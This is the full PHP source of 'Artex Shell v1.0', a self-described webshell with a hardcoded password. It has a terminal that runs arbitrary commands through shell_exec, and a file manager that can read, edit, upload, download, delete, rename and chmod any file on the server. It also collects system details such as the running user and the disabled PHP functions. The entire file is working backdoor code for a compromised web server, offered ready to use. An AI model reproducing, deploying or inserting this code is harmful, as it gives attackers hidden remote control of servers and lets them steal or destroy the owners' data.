<?php
/**
 * Artex Shell v1.0 - self-contained single-file PHP webshell
 * PHP 8.x compatible (no eval/assert/create_function/each, no deprecated syntax)
 * Auth: POST/GET parameter "artex" = password; session cookie after login.
 * Command: parameter "cmd" (plain text) or act=exec (JSON)
 */
declare(strict_types=1);

error_reporting(0);
@set_time_limit(0);
@ini_set('display_errors', '0');

const AR_PASS = 'artex';
const AR_SESS = 'artexsh';

@session_name(AR_SESS);
@session_start();

$authed = !empty($_SESSION['ar_ok']);

if (isset($_GET['logout'])) {
    $_SESSION = [];
    @session_destroy();
    $authed = false;
}

if (!$authed && isset($_REQUEST['artex']) && is_string($_REQUEST['artex']) && hash_equals(AR_PASS, $_REQUEST['artex'])) {
    $authed = true;
    $_SESSION['ar_ok'] = true;
}

@session_write_close();

function ar_json(array $d): void {
    header('Content-Type: application/json; charset=utf-8');
    echo json_encode($d, JSON_UNESCAPED_UNICODE | JSON_UNESCAPED_SLASHES);
    exit;
}

function ar_err(string $m, int $code = 400): void {
    http_response_code($code);
    header('Content-Type: application/json; charset=utf-8');
    echo json_encode(['ok' => false, 'error' => $m], JSON_UNESCAPED_UNICODE | JSON_UNESCAPED_SLASHES);
    exit;
}

function ar_perm(string $p): string {
    $perms = @fileperms($p);
    if ($perms === false) return '';
    return substr(sprintf('%o', $perms), -4);
}

function ar_owner(string $p): string {
    $uid = @fileowner($p);
    if ($uid === false) return '';
    if (function_exists('posix_getpwuid')) {
        $u = @posix_getpwuid($uid);
        if (is_array($u) && isset($u['name'])) return (string)$u['name'];
    }
    return (string)$uid;
}

function ar_rrmdir(string $dir): bool {
    if (!is_dir($dir) || is_link($dir)) return @unlink($dir);
    $dh = @opendir($dir);
    if ($dh === false) return false;
    while (($e = readdir($dh)) !== false) {
        if ($e === '.' || $e === '..') continue;
        $p = rtrim($dir, '/') . '/' . $e;
        if (is_dir($p) && !is_link($p)) { ar_rrmdir($p); } else { @unlink($p); }
    }
    closedir($dh);
    return @rmdir($dir);
}

$isApi = isset($_REQUEST['act']) || isset($_REQUEST['cmd']);

if (!$authed) {
    if ($isApi) {
        http_response_code(403);
        header('Content-Type: text/plain; charset=utf-8');
        echo 'AUTH REQUIRED';
        exit;
    }
    header('Content-Type: text/html; charset=utf-8');
    header('Cache-Control: no-store, no-cache, must-revalidate');
    ?><!DOCTYPE html>
<html lang="en">
<head>
<meta charset="utf-8">
<meta name="viewport" content="width=device-width, initial-scale=1">
<title>Artex Shell — Login</title>
<style>
:root{--bg:#0b0f14;--bg2:#121821;--fg:#d8e0ea;--muted:#7d8b9d;--acc:#31d6a7;--border:#243040}
*{box-sizing:border-box}
html,body{margin:0;padding:0;height:100%;font-family:ui-monospace,SFMono-Regular,Menlo,Consolas,monospace;background:var(--bg);color:var(--fg);font-size:14px}
body{display:flex;align-items:center;justify-content:center;background:radial-gradient(1200px 600px at 50% -10%,#14303a 0%,var(--bg) 60%)}
.box{width:340px;padding:30px 28px;background:var(--bg2);border:1px solid var(--border);border-radius:14px;box-shadow:0 20px 60px rgba(0,0,0,.5)}
.logo{font-size:22px;font-weight:700;letter-spacing:2px;color:var(--acc);text-align:center}
.logo span{display:block;font-size:11px;letter-spacing:4px;color:var(--muted);font-weight:400;margin-top:4px}
h1{font-size:13px;font-weight:400;color:var(--muted);text-align:center;margin:18px 0 16px}
input[type=password]{width:100%;padding:11px 12px;border-radius:8px;border:1px solid var(--border);background:#0d131b;color:var(--fg);font-size:14px;outline:none}
input[type=password]:focus{border-color:var(--acc)}
button{width:100%;margin-top:12px;padding:11px;border:0;border-radius:8px;background:var(--acc);color:#04130d;font-weight:700;font-size:14px;cursor:pointer}
button:hover{filter:brightness(1.1)}
.hint{margin-top:16px;text-align:center;font-size:11px;color:var(--muted)}
</style>
</head>
<body>
<div class="box">
  <div class="logo">&#9673; ARTEX<span>SHELL</span></div>
  <h1>Enter password to continue</h1>
  <form method="post" action="">
    <input type="password" name="artex" placeholder="password" autofocus required>
    <button type="submit">Unlock</button>
  </form>
  <div class="hint">PHP 8.x &middot; self-contained single-file</div>
</div>
</body>
</html>
<?php
    exit;
}

$act = isset($_REQUEST['act']) ? (string)$_REQUEST['act'] : '';

if ($act === '') {
    if (isset($_REQUEST['cmd'])) {
        $cmd = (string)$_REQUEST['cmd'];
        $cwd = isset($_REQUEST['cwd']) ? (string)$_REQUEST['cwd'] : '';
        if ($cwd === '' || !is_dir($cwd)) { $cwd = getcwd() ?: '/var/www/html'; }
        header('Content-Type: text/plain; charset=utf-8');
        echo (string)@shell_exec('cd ' . escapeshellarg($cwd) . ' 2>/dev/null; ' . $cmd . ' 2>&1');
        exit;
    }
    header('Content-Type: text/html; charset=utf-8');
    header('Cache-Control: no-store, no-cache, must-revalidate');
    ?><!DOCTYPE html>
<html lang="en">
<head>
<meta charset="utf-8">
<meta name="viewport" content="width=device-width, initial-scale=1">
<title>Artex Shell — Web File Manager</title>
<style>
:root{--bg:#0b0f14;--bg2:#121821;--bg3:#182231;--fg:#d8e0ea;--muted:#7d8b9d;--acc:#31d6a7;--acc2:#5aa9ff;--red:#ff5d6c;--border:#243040;--mono:ui-monospace,SFMono-Regular,Menlo,Consolas,monospace}
*{box-sizing:border-box}
html,body{margin:0;padding:0;height:100%;font-family:var(--mono);background:var(--bg);color:var(--fg);font-size:13.5px}
body{display:flex;flex-direction:column;min-height:100vh}
.topbar{display:flex;align-items:center;gap:14px;padding:10px 16px;background:var(--bg2);border-bottom:1px solid var(--border);flex-wrap:wrap}
.brand{font-weight:700;font-size:16px;letter-spacing:1px;color:var(--acc);white-space:nowrap}
.brand small{color:var(--muted);font-weight:400;font-size:10px;letter-spacing:2px;margin-left:6px}
.quick{display:flex;gap:6px;flex:1;min-width:260px}
.quick input{flex:1;padding:7px 10px;border-radius:7px;border:1px solid var(--border);background:#0d131b;color:var(--fg);font-family:var(--mono);font-size:13px;outline:none}
.quick input:focus{border-color:var(--acc)}
.btn{padding:6px 11px;border:1px solid var(--border);border-radius:7px;background:var(--bg3);color:var(--fg);cursor:pointer;font-family:var(--mono);font-size:12.5px}
.btn:hover{border-color:var(--acc);color:var(--acc)}
.btn.acc{background:var(--acc);color:#04130d;border-color:var(--acc);font-weight:700}
.btn.red:hover{border-color:var(--red);color:var(--red)}
.meta{color:var(--muted);font-size:12px;white-space:nowrap}
.meta a{color:var(--acc2);text-decoration:none}
.quickout{margin:0;padding:8px 16px;background:#060a0e;border-bottom:1px solid var(--border);white-space:pre-wrap;max-height:120px;overflow:auto;font-size:12.5px;color:#b9c6d6}
.tabs{display:flex;gap:4px;padding:8px 16px 0;background:var(--bg2);border-bottom:1px solid var(--border)}
.tab{padding:8px 16px;border:1px solid transparent;border-bottom:0;border-radius:8px 8px 0 0;background:transparent;color:var(--muted);cursor:pointer;font-family:var(--mono);font-size:13px}
.tab.active{background:var(--bg);border-color:var(--border);color:var(--acc)}
main{flex:1;display:flex;flex-direction:column;min-height:0}
.panel{display:none;padding:12px 16px;flex:1;min-height:0;overflow:auto}
.panel.active{display:block}
.pathbar{display:flex;gap:6px;align-items:center;margin-bottom:10px;flex-wrap:wrap}
.pathbar input{flex:1;min-width:220px;padding:7px 10px;border-radius:7px;border:1px solid var(--border);background:#0d131b;color:var(--fg);font-family:var(--mono);outline:none}
table.files{width:100%;border-collapse:collapse}
table.files th{text-align:left;padding:6px 8px;color:var(--muted);font-weight:400;font-size:11.5px;border-bottom:1px solid var(--border);white-space:nowrap}
table.files td{padding:5px 8px;border-bottom:1px solid #18202c;vertical-align:middle}
table.files tr:hover td{background:#10161f}
table.files a{color:var(--fg);text-decoration:none;cursor:pointer}
table.files a:hover{color:var(--acc)}
td.name a{word-break:break-all}
.acts{white-space:nowrap}
.acts button{padding:2px 7px;font-size:11px;margin-left:4px}
.term-wrap{display:flex;flex-direction:column;height:100%;min-height:380px}
#termout{flex:1;margin:0;padding:12px;background:#060a0e;border:1px solid var(--border);border-radius:8px;overflow:auto;white-space:pre-wrap;word-break:break-all;font-size:13px;color:#c9d7e6}
.term-in{display:flex;gap:8px;align-items:center;margin-top:8px}
.term-in .prompt{color:var(--acc);font-weight:700}
.term-in input{flex:1;padding:8px 10px;border-radius:7px;border:1px solid var(--border);background:#0d131b;color:var(--fg);font-family:var(--mono);outline:none}
.modal{position:fixed;inset:0;background:rgba(0,0,0,.65);display:none;align-items:center;justify-content:center;z-index:50;padding:20px}
.modal-box{width:min(920px,96vw);height:min(78vh,760px);display:flex;flex-direction:column;background:var(--bg2);border:1px solid var(--border);border-radius:12px;overflow:hidden}
.modal-head{display:flex;justify-content:space-between;align-items:center;padding:8px 12px;border-bottom:1px solid var(--border);font-size:13px;color:var(--acc)}
#modal-text{flex:1;width:100%;border:0;outline:none;resize:none;background:#0d131b;color:var(--fg);padding:12px;font-family:var(--mono);font-size:13px}
#modal-text.readonly{color:#aebccb}
.upbox{max-width:620px}
.upbox label{display:block;margin:10px 0 4px;color:var(--muted);font-size:12px}
.upbox input[type=text],.upbox input[type=file]{width:100%;padding:8px 10px;border-radius:7px;border:1px solid var(--border);background:#0d131b;color:var(--fg);font-family:var(--mono)}
.kv{width:100%;max-width:760px;border-collapse:collapse}
.kv td{padding:6px 8px;border-bottom:1px solid #18202c}
.kv td:first-child{color:var(--muted);width:200px}
.toast{position:fixed;right:16px;bottom:16px;background:var(--bg3);border:1px solid var(--acc);padding:10px 14px;border-radius:8px;z-index:99;display:none;max-width:420px}
</style>
</head>
<body>
<div class="topbar">
  <div class="brand">&#9673; ARTEX<small>SHELL v1.0</small></div>
  <div class="quick">
    <input id="quickcmd" placeholder="quick command (e.g. id; whoami)">
    <button class="btn acc" onclick="runQuick()">Run</button>
  </div>
  <div class="meta"><span id="whoami">...</span> &nbsp;|&nbsp; <a href="?logout=1">logout</a></div>
</div>
<pre id="quickout" class="quickout" style="display:none"></pre>
<div class="tabs">
  <button class="tab active" data-tab="files">&#128193; File Manager</button>
  <button class="tab" data-tab="term">&#128187; Terminal</button>
  <button class="tab" data-tab="upload">&#11014; Upload</button>
  <button class="tab" data-tab="info">&#8505; Info</button>
</div>
<main>
  <section id="panel-files" class="panel active">
    <div class="pathbar">
      <button class="btn" id="btn-up" onclick="goParent()">&#11014; Up</button>
      <input id="curpath" value="/var/www/html" spellcheck="false">
      <button class="btn" onclick="loadList(document.getElementById('curpath').value)">Go</button>
      <button class="btn" onclick="loadList(CUR)">&#8635; Refresh</button>
      <button class="btn" onclick="newFolder()">&#43; Folder</button>
      <button class="btn" onclick="switchTab('upload')">&#11014; Upload</button>
    </div>
    <table class="files">
      <thead><tr><th>Name</th><th>Size</th><th>Perm</th><th>Owner</th><th>Modified</th><th>Actions</th></tr></thead>
      <tbody id="filelist"></tbody>
    </table>
  </section>

  <section id="panel-term" class="panel">
    <div class="term-wrap">
      <pre id="termout"></pre>
      <div class="term-in">
        <span class="prompt">$</span>
        <input id="terminput" placeholder="type command and press Enter (cwd = current directory)">
        <button class="btn acc" onclick="runTerm()">Run</button>
      </div>
    </div>
  </section>

  <section id="panel-upload" class="panel">
    <div class="upbox">
      <label>Target directory</label>
      <input type="text" id="uppath" value="/var/www/html">
      <label>File</label>
      <input type="file" id="upfile">
      <div style="margin-top:12px"><button class="btn acc" onclick="doUpload()">Upload</button></div>
      <pre id="upout" style="margin-top:12px;color:#8fa0b3;white-space:pre-wrap"></pre>
    </div>
  </section>

  <section id="panel-info" class="panel">
    <table class="kv" id="infotable"></table>
  </section>
</main>

<div id="modal" class="modal">
  <div class="modal-box">
    <div class="modal-head">
      <span id="modal-title"></span>
      <span>
        <button class="btn" id="modal-save" onclick="saveFile()">Save</button>
        <button class="btn" onclick="closeModal()">&#10005; Close</button>
      </span>
    </div>
    <textarea id="modal-text" spellcheck="false"></textarea>
  </div>
</div>
<div id="toast" class="toast"></div>

<script>
var CUR = '/var/www/html';
var VIEW_PATH = '';
var VIEW_READONLY = true;

function q(id){ return document.getElementById(id); }
function toast(msg){
  var t = q('toast'); t.textContent = msg; t.style.display = 'block';
  clearTimeout(t._tm); t._tm = setTimeout(function(){ t.style.display='none'; }, 3500);
}
function fmtSize(n){
  if (n === null || n === undefined) return '';
  if (n < 1024) return n + ' B';
  if (n < 1024*1024) return (n/1024).toFixed(1) + ' KB';
  return (n/1024/1024).toFixed(2) + ' MB';
}
function fmtTime(t){ if(!t) return ''; try { return new Date(t*1000).toLocaleString(); } catch(e){ return t; } }
function b64decodeUtf8(b64){
  var bin = atob(b64); var arr = new Uint8Array(bin.length);
  for (var i=0;i<bin.length;i++) arr[i] = bin.charCodeAt(i);
  try { return new TextDecoder('utf-8').decode(arr); }
  catch(e){ return bin; }
}
async function api(act, extra){
  var fd = new FormData();
  fd.append('act', act);
  if (extra) for (var k in extra) fd.append(k, extra[k]);
  try {
    var r = await fetch(location.pathname, {method:'POST', body: fd, credentials:'same-origin'});
    var t = await r.text();
    try { return JSON.parse(t); }
    catch(e){ return {ok:false, error:'non-json response: '+t.slice(0,200)}; }
  } catch(e){ return {ok:false, error:String(e)}; }
}

function rowFor(it){
  var tr = document.createElement('tr');
  var td = document.createElement('td'); td.className='name';
  var a = document.createElement('a');
  var icon = it.dir ? '\uD83D\uDCC1 ' : (it.link ? '\uD83D\uDD17 ' : '\uD83D\uDCC4 ');
  a.textContent = icon + it.name;
  a.title = it.path;
  if (it.dir) a.onclick = function(){ loadList(it.path); };
  else a.onclick = function(){ openView(it.path); };
  td.appendChild(a); tr.appendChild(td);

  td = document.createElement('td'); td.textContent = it.dir ? '-' : fmtSize(it.size); tr.appendChild(td);
  td = document.createElement('td'); td.textContent = it.perm; tr.appendChild(td);
  td = document.createElement('td'); td.textContent = it.owner; tr.appendChild(td);
  td = document.createElement('td'); td.textContent = fmtTime(it.mtime); tr.appendChild(td);

  td = document.createElement('td'); td.className = 'acts';
  if (!it.dir) {
    var b = document.createElement('button'); b.className='btn'; b.textContent='Edit';
    b.onclick = function(){ openView(it.path); }; td.appendChild(b);
    var b2 = document.createElement('button'); b2.className='btn'; b2.textContent='DL';
    b2.onclick = function(){ window.location = location.pathname + '?act=download&path=' + encodeURIComponent(it.path); }; td.appendChild(b2);
  }
  var b3 = document.createElement('button'); b3.className='btn red'; b3.textContent='Del';
  b3.onclick = function(){ delPath(it.path); }; td.appendChild(b3);
  tr.appendChild(td);
  return tr;
}

async function loadList(p){
  var d = await api('ls', {path: p || CUR});
  if (!d.ok) { toast('ls error: ' + d.error); return; }
  CUR = d.path;
  q('curpath').value = CUR;
  q('uppath').value = CUR;
  q('btn-up').disabled = (CUR === '/');
  var tb = q('filelist'); tb.innerHTML = '';
  if (!d.items.length) {
    var tr = document.createElement('tr');
    var td = document.createElement('td'); td.colSpan = 6; td.textContent = '(empty directory)';
    tr.appendChild(td); tb.appendChild(tr);
  } else {
    for (var i=0;i<d.items.length;i++) tb.appendChild(rowFor(d.items[i]));
  }
}

function goParent(){
  var parts = CUR.replace(/\/+$/,'').split('/');
  parts.pop();
  var p = parts.join('/'); if (p === '') p = '/';
  loadList(p);
}

async function openView(path){
  var d = await api('view', {path: path});
  if (!d.ok) { toast('view error: ' + d.error); return; }
  VIEW_PATH = path;
  VIEW_READONLY = !d.writable;
  q('modal-title').textContent = path + '  (' + fmtSize(d.size) + ')';
  q('modal-text').value = b64decodeUtf8(d.b64);
  q('modal-text').readOnly = VIEW_READONLY;
  q('modal-save').style.display = VIEW_READONLY ? 'none' : 'inline-block';
  q('modal').style.display = 'flex';
}
function closeModal(){ q('modal').style.display = 'none'; }
async function saveFile(){
  if (VIEW_READONLY) { toast('readonly'); return; }
  var d = await api('save', {path: VIEW_PATH, content: q('modal-text').value});
  if (d.ok) { toast('saved ' + d.bytes + ' bytes'); closeModal(); loadList(CUR); }
  else toast('save error: ' + d.error);
}
async function delPath(path){
  if (!confirm('Delete ' + path + ' ?')) return;
  var d = await api('delete', {path: path});
  if (d.ok) { toast('deleted'); loadList(CUR); } else toast('delete error: ' + d.error);
}
async function newFolder(){
  var name = prompt('New folder name:');
  if (!name) return;
  var d = await api('mkdir', {path: CUR, name: name});
  if (d.ok) { toast('created'); loadList(CUR); } else toast('mkdir error: ' + d.error);
}

async function doUpload(){
  var f = q('upfile').files[0];
  if (!f) { toast('choose a file first'); return; }
  var fd = new FormData();
  fd.append('act', 'upload'); fd.append('file', f); fd.append('path', q('uppath').value || CUR);
  q('upout').textContent = 'uploading...';
  try {
    var r = await fetch(location.pathname, {method:'POST', body: fd});
    var d = await r.json();
    if (d.ok) { q('upout').textContent = 'OK -> ' + d.path + ' (' + fmtSize(d.size) + ')'; loadList(CUR); }
    else { q('upout').textContent = 'ERROR: ' + d.error; }
  } catch(e){ q('upout').textContent = 'ERROR: ' + e; }
}

async function runTerm(){
  var inp = q('terminput'); var cmd = inp.value.trim();
  if (!cmd) return;
  inp.value = '';
  var out = q('termout');
  out.textContent += '\n$ ' + cmd + '\n';
  var d = await api('exec', {cmd: cmd, cwd: CUR});
  out.textContent += d.ok ? (d.out || '') : ('ERROR: ' + d.error);
  out.scrollTop = out.scrollHeight;
}

async function runQuick(){
  var cmd = q('quickcmd').value.trim();
  if (!cmd) return;
  var box = q('quickout'); box.style.display = 'block';
  box.textContent = '$ ' + cmd + '\n';
  var d = await api('exec', {cmd: cmd, cwd: CUR});
  box.textContent += d.ok ? (d.out || '') : ('ERROR: ' + d.error);
}

async function loadInfo(){
  var d = await api('info');
  if (!d.ok) return;
  q('whoami').textContent = (d.user || '?') + '@' + (d.os || '').split(' ')[0];
  var tbl = q('infotable'); tbl.innerHTML = '';
  var show = {php:'PHP version', sapi:'SAPI', os:'OS', user:'User', cwd:'CWD', docroot:'DOCUMENT_ROOT', server:'Server', disable_functions:'disable_functions', memory_limit:'memory_limit', upload_max:'upload_max_filesize'};
  for (var k in show) {
    var tr = document.createElement('tr');
    var td1 = document.createElement('td'); td1.textContent = show[k];
    var td2 = document.createElement('td'); td2.textContent = (d[k] === '' || d[k] === undefined || d[k] === null) ? '-' : String(d[k]);
    tr.appendChild(td1); tr.appendChild(td2); tbl.appendChild(tr);
  }
}

function switchTab(name){
  var tabs = document.querySelectorAll('.tab');
  for (var i=0;i<tabs.length;i++) tabs[i].classList.toggle('active', tabs[i].getAttribute('data-tab') === name);
  var panels = document.querySelectorAll('.panel');
  for (var j=0;j<panels.length;j++) panels[j].classList.toggle('active', panels[j].id === 'panel-' + name);
  if (name === 'info') loadInfo();
  if (name === 'term') { var t = q('terminput'); if (t) t.focus(); }
}

document.addEventListener('DOMContentLoaded', function(){
  var tabs = document.querySelectorAll('.tab');
  for (var i=0;i<tabs.length;i++) {
    tabs[i].addEventListener('click', function(){ switchTab(this.getAttribute('data-tab')); });
  }
  q('terminput').addEventListener('keydown', function(e){ if (e.key === 'Enter') runTerm(); });
  q('quickcmd').addEventListener('keydown', function(e){ if (e.key === 'Enter') runQuick(); });
  q('curpath').addEventListener('keydown', function(e){ if (e.key === 'Enter') loadList(this.value); });
  q('modal').addEventListener('click', function(e){ if (e.target === this) closeModal(); });
  loadList(CUR);
  loadInfo();
});
</script>
</body>
</html>
<?php
    exit;
}

switch ($act) {
    case 'ls': {
        $path = isset($_REQUEST['path']) ? (string)$_REQUEST['path'] : '';
        if ($path === '' || !is_dir($path)) $path = '/var/www/html';
        $real = realpath($path);
        if ($real === false || !is_dir($real)) ar_err('directory not found');
        if (!is_readable($real)) ar_err('permission denied');
        $dh = @opendir($real);
        if ($dh === false) ar_err('cannot open directory');
        $items = [];
        while (($n = readdir($dh)) !== false) {
            if ($n === '.' || $n === '..') continue;
            $p = ($real === '/') ? ('/' . $n) : ($real . '/' . $n);
            $isdir = is_dir($p) && !is_link($p);
            $items[] = [
                'name' => $n,
                'path' => $p,
                'dir' => $isdir,
                'link' => is_link($p),
                'size' => $isdir ? 0 : (int)@filesize($p),
                'perm' => ar_perm($p),
                'mtime' => (int)@filemtime($p),
                'owner' => ar_owner($p),
                'writable' => is_writable($p),
            ];
        }
        closedir($dh);
        usort($items, function (array $a, array $b): int {
            if ($a['dir'] !== $b['dir']) return $a['dir'] ? -1 : 1;
            return strcasecmp($a['name'], $b['name']);
        });
        ar_json(['ok' => true, 'path' => $real, 'parent' => ($real === '/' ? '/' : dirname($real)), 'items' => $items]);
    }

    case 'view': {
        $p = isset($_REQUEST['path']) ? (string)$_REQUEST['path'] : '';
        if ($p === '' || !is_file($p)) ar_err('file not found');
        $sz = (int)@filesize($p);
        if ($sz > 8 * 1024 * 1024) ar_err('file too large for editor');
        $data = @file_get_contents($p);
        if ($data === false) ar_err('cannot read file');
        ar_json(['ok' => true, 'path' => $p, 'size' => $sz, 'writable' => is_writable($p), 'b64' => base64_encode($data)]);
    }

    case 'save': {
        $p = isset($_POST['path']) ? (string)$_POST['path'] : '';
        $content = isset($_POST['content']) ? (string)$_POST['content'] : '';
        if ($p === '') ar_err('no path');
        $n = @file_put_contents($p, $content);
        if ($n === false) ar_err('write failed');
        ar_json(['ok' => true, 'path' => $p, 'bytes' => $n]);
    }

    case 'upload': {
        if (!isset($_FILES['file']) || !is_array($_FILES['file'])) ar_err('no file');
        $f = $_FILES['file'];
        if ((int)($f['error'] ?? UPLOAD_ERR_NO_FILE) !== UPLOAD_ERR_OK) ar_err('upload error code ' . (string)($f['error'] ?? '?'));
        $dir = isset($_POST['path']) ? (string)$_POST['path'] : '/var/www/html';
        if (!is_dir($dir)) ar_err('bad target directory');
        $name = basename((string)($f['name'] ?? 'upload.bin'));
        if ($name === '' || $name === '.' || $name === '..') ar_err('bad filename');
        $dest = rtrim($dir, '/') . '/' . $name;
        $ok = @move_uploaded_file((string)$f['tmp_name'], $dest);
        if (!$ok) $ok = @copy((string)$f['tmp_name'], $dest);
        if (!$ok) ar_err('move failed');
        ar_json(['ok' => true, 'path' => $dest, 'size' => (int)@filesize($dest)]);
    }

    case 'download': {
        $p = isset($_REQUEST['path']) ? (string)$_REQUEST['path'] : '';
        if ($p === '' || !is_file($p)) { http_response_code(404); exit('not found'); }
        header('Content-Type: application/octet-stream');
        header('Content-Disposition: attachment; filename="' . str_replace('"', '', basename($p)) . '"');
        header('Content-Length: ' . (string)@filesize($p));
        @readfile($p);
        exit;
    }

    case 'delete': {
        $p = isset($_REQUEST['path']) ? (string)$_REQUEST['path'] : '';
        if ($p === '' || $p === '/') ar_err('refused');
        if (!file_exists($p) && !is_link($p)) ar_err('not found');
        $ok = (is_dir($p) && !is_link($p)) ? ar_rrmdir($p) : @unlink($p);
        ar_json(['ok' => $ok, 'path' => $p]);
    }

    case 'mkdir': {
        $dir = isset($_REQUEST['path']) ? (string)$_REQUEST['path'] : '/var/www/html';
        $name = trim((string)($_REQUEST['name'] ?? ''));
        if ($name === '' || str_contains($name, '/')) ar_err('bad folder name');
        $dest = rtrim($dir, '/') . '/' . $name;
        if (!@mkdir($dest, 0755)) ar_err('mkdir failed');
        ar_json(['ok' => true, 'path' => $dest]);
    }

    case 'rename': {
        $p = isset($_REQUEST['path']) ? (string)$_REQUEST['path'] : '';
        $to = isset($_REQUEST['to']) ? (string)$_REQUEST['to'] : '';
        if ($p === '' || $to === '') ar_err('need path and to');
        if (!@rename($p, $to)) ar_err('rename failed');
        ar_json(['ok' => true, 'path' => $to]);
    }

    case 'chmod': {
        $p = isset($_REQUEST['path']) ? (string)$_REQUEST['path'] : '';
        $mode = isset($_REQUEST['mode']) ? (string)$_REQUEST['mode'] : '';
        if ($p === '' || !preg_match('/^[0-7]{3,4}$/', $mode)) ar_err('bad path/mode');
        $ok = @chmod($p, intval($mode, 8));
        ar_json(['ok' => $ok]);
    }

    case 'exec': {
        $cmd = isset($_REQUEST['cmd']) ? (string)$_REQUEST['cmd'] : '';
        $cwd = isset($_REQUEST['cwd']) ? (string)$_REQUEST['cwd'] : '';
        if ($cwd === '' || !is_dir($cwd)) $cwd = getcwd() ?: '/var/www/html';
        $out = @shell_exec('cd ' . escapeshellarg($cwd) . ' 2>/dev/null; ' . $cmd . ' 2>&1');
        ar_json(['ok' => true, 'cmd' => $cmd, 'cwd' => $cwd, 'out' => (string)$out]);
    }

    case 'info': {
        $u = '';
        if (function_exists('posix_geteuid') && function_exists('posix_getpwuid')) {
            $x = @posix_getpwuid(posix_geteuid());
            if (is_array($x)) $u = (string)($x['name'] ?? '');
        }
        ar_json([
            'ok' => true,
            'php' => PHP_VERSION,
            'sapi' => PHP_SAPI,
            'os' => php_uname(),
            'user' => $u,
            'cwd' => getcwd(),
            'docroot' => (string)($_SERVER['DOCUMENT_ROOT'] ?? ''),
            'server' => (string)($_SERVER['SERVER_SOFTWARE'] ?? ''),
            'disable_functions' => (string)ini_get('disable_functions'),
            'memory_limit' => (string)ini_get('memory_limit'),
            'upload_max' => (string)ini_get('upload_max_filesize'),
        ]);
    }

    default:
        ar_err('unknown action');
}
